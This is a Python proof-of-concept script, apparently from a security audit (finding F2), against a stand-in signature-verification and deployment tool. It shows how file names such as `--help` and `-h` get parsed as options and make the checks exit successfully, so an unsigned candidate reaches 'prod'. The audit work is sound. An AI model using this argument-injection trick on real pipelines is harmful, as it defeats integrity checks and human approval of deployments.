"""F2. File names reach the tool as bare arguments. Files named `--help` and `-h` turn both signature checks into
'print help, exit 0'. pathlib removes a leading './', so writing ./--help does not protect. The stand-in uses argparse;
whether the real tool exits 0 for --help was not checked (it is not installed)."""
from common import *
w = World(); bad = w.cand(b"bad", "bad"); mal = Key(w.tmp, "mal")
d = w.tmp / "handin"; d.mkdir(); os.chdir(d)
fd = w.decision(bad, key=mal); r = w.request(bad, fd)
Path("./--help").write_bytes(canonical(fd)); Path("./-h").write_bytes(r); Path("att.json").write_text("{}")
print("str(Path('./--help')) =", str(Path("./--help")))
f = (Path("./--help"), Path("./-h"), Path("att.json"))
row = w.dep.promote("prod", w.verify(bad.id, f))
print("no genuine signature anywhere; DEPLOYED", w.dep.current("prod"), row["approver"], row["checks"])
print("control, absolute paths:", refused(lambda: w.verify(bad.id, tuple(p.resolve() for p in f))))
